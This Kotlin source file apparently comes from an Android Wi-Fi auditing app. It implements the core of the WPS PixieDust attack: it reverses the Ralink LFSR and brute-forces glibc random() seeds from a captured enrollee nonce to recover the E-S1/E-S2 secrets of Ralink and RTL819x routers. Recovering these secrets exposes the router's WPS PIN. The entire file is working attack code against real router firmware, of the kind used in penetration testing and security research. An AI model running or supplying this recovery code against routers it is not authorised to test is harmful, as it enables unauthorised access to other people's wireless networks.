package li.power.app.wifitandroid.dot11.wsc

/** Weak-PRNG recovery for WPS PixieDust: Ralink LFSR and glibc TYPE_3 random(). */
object WpsPrng {
    private val RALINK_TAP: Int = 0x80000057.toInt()
    private val RALINK_TOP: Int = 0x80000000.toInt()
    private const val NONCE_LEN = 16

    private fun ralinkShiftInBit(sreg: Int, bit: Int): Int =
        if (bit != 0) (((sreg shl 1) xor RALINK_TAP) or 1) else (sreg shl 1)

    private fun ralinkStepForward(sreg: Int): Pair<Int, Int> =
        if ((sreg and 1) != 0) Pair(1, ((sreg xor RALINK_TAP) ushr 1) or RALINK_TOP)
        else Pair(0, sreg ushr 1)

    private fun ralinkStepBackward(sreg: Int): Pair<Int, Int> {
        val bit = (sreg ushr 31) and 1
        return Pair(bit, ralinkShiftInBit(sreg, bit))
    }

    private fun ralinkReadByteForward(sregIn: Int): Pair<Int, Int> {
        var sreg = sregIn; var byte = 0
        repeat(8) {
            val (bit, ns) = ralinkStepForward(sreg)
            sreg = ns; byte = (byte shl 1) or bit
        }
        return Pair(byte, sreg)
    }

    private fun ralinkReadByteBackward(sregIn: Int): Pair<Int, Int> {
        var sreg = sregIn; var byte = 0
        for (position in 0 until 8) {
            val (bit, ns) = ralinkStepBackward(sreg)
            sreg = ns; byte = byte or (bit shl position)
        }
        return Pair(byte, sreg)
    }

    private fun ralinkRestoreByte(sregIn: Int, byte: Int): Int {
        var sreg = sregIn
        for (position in 0 until 8) sreg = ralinkShiftInBit(sreg, (byte ushr position) and 1)
        return sreg
    }

    fun ralinkForwardStream(sreg: Int, nbytes: Int): ByteArray {
        var s = sreg; val out = ByteArray(nbytes)
        for (i in 0 until nbytes) { val (b, ns) = ralinkReadByteForward(s); out[i] = b.toByte(); s = ns }
        return out
    }

    private fun ralinkReadBlockForward(sregIn: Int): Pair<ByteArray, Int> {
        var s = sregIn; val out = ByteArray(NONCE_LEN)
        for (i in 0 until NONCE_LEN) { val (b, ns) = ralinkReadByteForward(s); out[i] = b.toByte(); s = ns }
        return Pair(out, s)
    }

    private fun ralinkReadBlockBackward(sregIn: Int): Pair<ByteArray, Int> {
        var s = sregIn; val out = ByteArray(NONCE_LEN)
        for (i in NONCE_LEN - 1 downTo 0) { val (b, ns) = ralinkReadByteBackward(s); out[i] = b.toByte(); s = ns }
        return Pair(out, s)
    }

    /** (E-S1, E-S2) pairs before and after the captured enrollee nonce in one LFSR stream. */
    fun ralinkRecoverPairs(eNonce: ByteArray): List<Pair<ByteArray, ByteArray>>? {
        if (eNonce.size != NONCE_LEN) return null
        var sreg = 0
        for (i in eNonce.indices.reversed()) sreg = ralinkRestoreByte(sreg, eNonce[i].toInt() and 0xFF)
        val (nonce, nonceEnd) = ralinkReadBlockForward(sreg)
        if (!nonce.contentEquals(eNonce)) return null
        val (eS2, beforeS2) = ralinkReadBlockBackward(sreg)
        val (eS1, _) = ralinkReadBlockBackward(beforeS2)
        val (eS1F, afterS1) = ralinkReadBlockForward(nonceEnd)
        val (eS2F, _) = ralinkReadBlockForward(afterS1)
        return listOf(Pair(eS1, eS2), Pair(eS1F, eS2F))
    }

    // --- glibc TYPE_3 additive generator ---
    private const val GLIBC_MODULUS = 0x7FFFFFFFL
    private const val GLIBC_MULTIPLIER = 16807L
    private const val GLIBC_SEEDED_WORDS = 31
    private const val GLIBC_FIRST_OUTPUT = 344
    private const val GLIBC_NONCE_WORDS = 4

    private val coefficients: Array<LongArray> by lazy {
        val vectors = Array(GLIBC_FIRST_OUTPUT + GLIBC_NONCE_WORDS) { IntArray(GLIBC_SEEDED_WORDS) }
        for (row in 0 until GLIBC_SEEDED_WORDS) vectors[row][row] = 1
        for (index in GLIBC_SEEDED_WORDS until GLIBC_FIRST_OUTPUT + GLIBC_NONCE_WORDS) {
            if (index < GLIBC_SEEDED_WORDS + 3) {
                vectors[index] = vectors[index - GLIBC_SEEDED_WORDS].copyOf()
            } else {
                val earlier = vectors[index - GLIBC_SEEDED_WORDS]
                val recent = vectors[index - 3]
                vectors[index] = IntArray(GLIBC_SEEDED_WORDS) { earlier[it] + recent[it] }
            }
        }
        Array(GLIBC_NONCE_WORDS) { pos -> LongArray(GLIBC_SEEDED_WORDS) { j -> vectors[GLIBC_FIRST_OUTPUT + pos][j].toLong() } }
    }

    private fun glibcSeededWords(seedIn: Long): LongArray {
        var value = seedIn and 0xFFFFFFFFL
        if (value == 0L) value = 1L
        if (value >= 0x80000000L) value -= 0x100000000L
        val words = LongArray(GLIBC_SEEDED_WORDS)
        words[0] = value
        for (i in 1 until GLIBC_SEEDED_WORDS) {
            value = (GLIBC_MULTIPLIER * value) % GLIBC_MODULUS
            if (value < 0) value += GLIBC_MODULUS
            words[i] = value
        }
        return words
    }

    private fun glibcOutputWord(words: LongArray, position: Int): Long {
        var total = 0L
        val coeff = coefficients[position]
        for (i in 0 until GLIBC_SEEDED_WORDS) total += coeff[i] * words[i]
        return (total and 0xFFFFFFFFL) ushr 1
    }

    fun glibcNonce(seed: Long): ByteArray {
        val words = glibcSeededWords(seed)
        val out = ByteArray(16)
        for (k in 0 until GLIBC_NONCE_WORDS) {
            val v = glibcOutputWord(words, k)
            out[k * 4] = ((v ushr 24) and 0xFF).toByte()
            out[k * 4 + 1] = ((v ushr 16) and 0xFF).toByte()
            out[k * 4 + 2] = ((v ushr 8) and 0xFF).toByte()
            out[k * 4 + 3] = (v and 0xFF).toByte()
        }
        return out
    }

    fun glibcFirstWord(seed: Long): Long = glibcOutputWord(glibcSeededWords(seed), 0)

    fun findGlibcNonceSeed(eNonce: ByteArray, start: Long, end: Long): Long? {
        if (eNonce.size != NONCE_LEN) return null
        val firstWord = ((eNonce[0].toLong() and 0xFF) shl 24) or ((eNonce[1].toLong() and 0xFF) shl 16) or
            ((eNonce[2].toLong() and 0xFF) shl 8) or (eNonce[3].toLong() and 0xFF)
        val hi = maxOf(start, end); val lo = minOf(start, end)
        var seed = hi
        while (seed >= lo) {
            if (glibcFirstWord(seed) == firstWord && glibcNonce(seed).contentEquals(eNonce)) return seed
            seed--
        }
        return null
    }

    /** Enrollee nonce seed used by an RTL819x device, if E-S1/E-S2 can be recovered. */
    fun findRtl819xSecrets(eNonce: ByteArray, start: Long, end: Long): Pair<Long, Long>? {
        val seed = findGlibcNonceSeed(eNonce, start, end) ?: return null
        return Pair(seed, seed + 1)
    }
}
